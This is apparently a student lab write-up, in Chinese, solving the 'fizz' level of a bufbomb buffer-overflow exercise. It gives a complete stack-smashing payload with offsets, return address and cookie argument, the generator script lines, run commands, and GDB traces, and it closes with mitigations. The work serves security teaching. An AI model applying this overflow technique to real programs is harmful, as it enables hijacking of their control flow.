# 2.2 fizz（必做）：参数类型正确就代表值有效吗？

[实验五 2.2](../实验五.pdf)指定 Level 1 fizz，对应[缓冲区溢出攻击实验说明](../materials/题目_缓冲区溢出攻击.pdf)中的同名关卡。原题要求让 `getbuf` 返回后转到 `fizz`，并让它的整数参数等于 `makecookie` 算出的 cookie。下面的地址、寄存器和输出来自 2026-12-26 的 SSH 复核，userid 为仓库默认的 `20241003223`，cookie 为 `0x6a64d17e`。命令都在 `labs/lab05` 目录运行。

## 1. 先读 `fizz`：它拿哪个槽和 cookie 比

```sh
objdump -M att --no-show-raw-insn --disassemble=fizz materials/bufbomb
```

```asm
08049402 <fizz>:
 8049402: push   %ebp
 8049403: mov    %esp,%ebp
 8049408: mov    0x8(%ebp),%edx
 804940b: mov    0x804d1a0,%eax
 8049410: cmp    %eax,%edx
 8049412: jne    8049436 <fizz+0x34>
 ...
 804942a: push   $0x1
 804942c: call   8049dbb <validate>
 ...
 804943c: push   $0x804b080
 8049441: call   8049060 <printf@plt>
 ...
 804944e: call   8049130 <exit@plt>
```

`0x8(%ebp)` 是第一个参数 `val`，`0x804d1a0` 存放全局 cookie。`cmp %eax,%edx` 相等时打印 `0x804b062` 处的 `"Fizz!: You called fizz(0x%x)\n"` 并调用 `validate(1)`；不等时打印 `0x804b080` 处的 `"Misfire: You called fizz(0x%x)\n"`。两条路径最后都执行 `exit(0)`，所以退出码本身分不出成功失败。

## 2. 用 `makecookie` 确认这组 userid 的 cookie

```sh
./materials/makecookie 20241003223
```

```text
0x6a64d17e
```

这个值与 `bufbomb -u 20241003223` 启动时打印的 `Cookie:` 一致，也是 `fizz` 要比较的 `0x804d1a0` 处的值。`make_payload.py` 的 `--cookie` 正是用来把该值写进输入的。

## 3. 返回地址之后的两个槽分别放什么

上一关量出的 `getbuf` 栈帧仍然有效：缓冲区从 `$ebp-0x67` 开始，返回地址在 `$ebp+4`。这次返回地址要写 `fizz` 的入口 `0x08049402`，按小端序是 `02 94 04 08`。

`getbuf` 的 `ret` 之后，`%esp` 指向旧 `%ebp+8`。`fizz` 紧接着执行 `push %ebp` 和 `mov %esp,%ebp`，新的 `%ebp` 等于旧 `%ebp+4`；因此它的 `0x8(%ebp)` 是旧 `%ebp+12`，也就是返回地址之后的**第二个**四字节槽。返回地址之后的第一个槽是 `fizz` 的返回地址；两条分支都 `exit(0)`，不会真的返回，所以填 0 即可。

以缓冲区开头为偏移 0，[make_payload.py](make_payload.py) 拼出的输入是：

| 偏移 | 内容 | 作用 |
|---:|---|---|
| 0–106 | 107 个 `0x41` | 填满缓冲区，经过保存的 `%ebp` |
| 107–110 | `02 94 04 08` | 把返回地址改成 `fizz` 入口 |
| 111–114 | `00 00 00 00` | 占位的 `fizz` 返回地址 |
| 115–118 | `7e d1 64 6a` | 参数 `val = 0x6a64d17e` |

对应脚本中的四行是：

```python
payload = b"A" * OFFSET_TO_RETURN
payload += little_endian(FIZZ)
payload += little_endian(0)
payload += little_endian(args.cookie)
```

占位返回地址包含四个零字节。`Gets` 用 `getc` 逐字节读取，只在换行或文件结束时停下，不把输入中的零当作字符串结尾，所以 `hex2raw` 转出的零字节仍会写进栈里。

## 4. 运行 `bufbomb`：要同时看到 `Fizz!` 和 `VALID`

```sh
cd labs/lab05
make -B build/t02-fizz.hex
materials/hex2raw < build/t02-fizz.hex > /tmp/lab05-fizz.raw
./materials/bufbomb -u 20241003223 < /tmp/lab05-fizz.raw
echo "exit=$?"
```

```text
Userid: 20241003223
Cookie: 0x6a64d17e
Type string:Fizz!: You called fizz(0x6a64d17e)
VALID
NICE JOB!
exit=0
```

`Fizz!` 后打印的值等于 cookie，接着出现 `VALID` 和 `NICE JOB!`，才说明参数比较通过并调用了 `validate(1)`。把 `--cookie` 改成 `0x6a64d17f` 生成另一份输入，同一个 userid 下会看到：

```text
Type string:Misfire: You called fizz(0x6a64d17f)
```

进程仍然以 0 退出，却没有 `VALID`。这条反例说明 `fizz` 确实在比较值；这里的问题不是“参数类型不对”，而是栈上的参数可以被 `getbuf` 的越界写入改掉。

## 5. 在 GDB 里看 `0x8(%ebp)` 的值

```gdb
set pagination off
break *0x8049c50
break *0x8049408
run -u 20241003223 < /tmp/lab05-fizz.raw
x/3wx $ebp+4
continue
p/x *(unsigned int*)($ebp+8)
p/x *(unsigned int*)0x804d1a0
si
si
p/x $edx
p/x $eax
continue
```

关键输出：

```text
Breakpoint 1, 0x08049c50 in getbuf ()
0x556833c4 <_reserved+1033156>:	0x08049402	0x00000000	0x6a64d17e
Breakpoint 2, 0x08049408 in fizz ()
$1 = 0x6a64d17e
$2 = 0x6a64d17e
0x0804940b in fizz ()
0x08049410 in fizz ()
$3 = 0x6a64d17e
$4 = 0x6a64d17e
```

第一个断点停在 `Gets` 返回之后，`x/3wx $ebp+4` 从返回地址开始读出三个四字节：`fizz` 入口、占位返回地址、参数。第二个断点停在 `fizz` 取参数之前，`$ebp+8` 处的值与全局 cookie 都是 `0x6a64d17e`；执行两次 `si` 后 `%edx` 和 `%eax` 也都是该值，接下来的比较走相等分支。

## 6. 换成 PDF 示例的 `0809NJU064`，结果相同吗？

用原题示例里的 userid 再生成一次输入：

```sh
python3 t02-fizz/make_payload.py --cookie 0x420e0c1b --output /tmp/lab05-fizz-0809.hex
materials/hex2raw < /tmp/lab05-fizz-0809.hex | ./materials/bufbomb -u 0809NJU064
```

```text
Userid: 0809NJU064
Cookie: 0x420e0c1b
Type string:Fizz!: You called fizz(0x420e0c1b)
VALID
NICE JOB!
```

cookie 随 userid 改变，不是程序里写死的常量。仓库把当前学号 `20241003223` 作为全部 Lab5 关卡的默认 userid；题面的 `0809NJU064` 是它自己的示例，两者都能通过这一关。

## 7. 为什么只检查参数值还不够

把 `getbuf` 里的 `lea -0x67(%ebp),%eax; push %eax; call Gets` 与 `fizz` 里的 `mov 0x8(%ebp),%edx` 放在一起看：`fizz` 收到的 `val` 来自一个没有长度检查的写入能改到的栈槽。只保留 `val == cookie` 的检查，挡不住把返回地址和参数一起安排好的输入。

要堵住根因，还是把 `Gets` 换成带目标长度的输入函数并检查实际长度；栈金丝雀会在函数返回前发现返回地址和帧指针被改写，PIE 与 ASLR 让写死的地址不再可靠。这里跳转的是程序已有的 `fizz`，没有在栈上执行新指令，所以单靠 NX 不能挡住这条路线。对本题，最直接的修复仍是取消无边界复制。

[源码](make_payload.py) · [配套说明](../details/t02-fizz.md) · [上题](../t01-smoke/README.md) · [实验目录](../README.md)
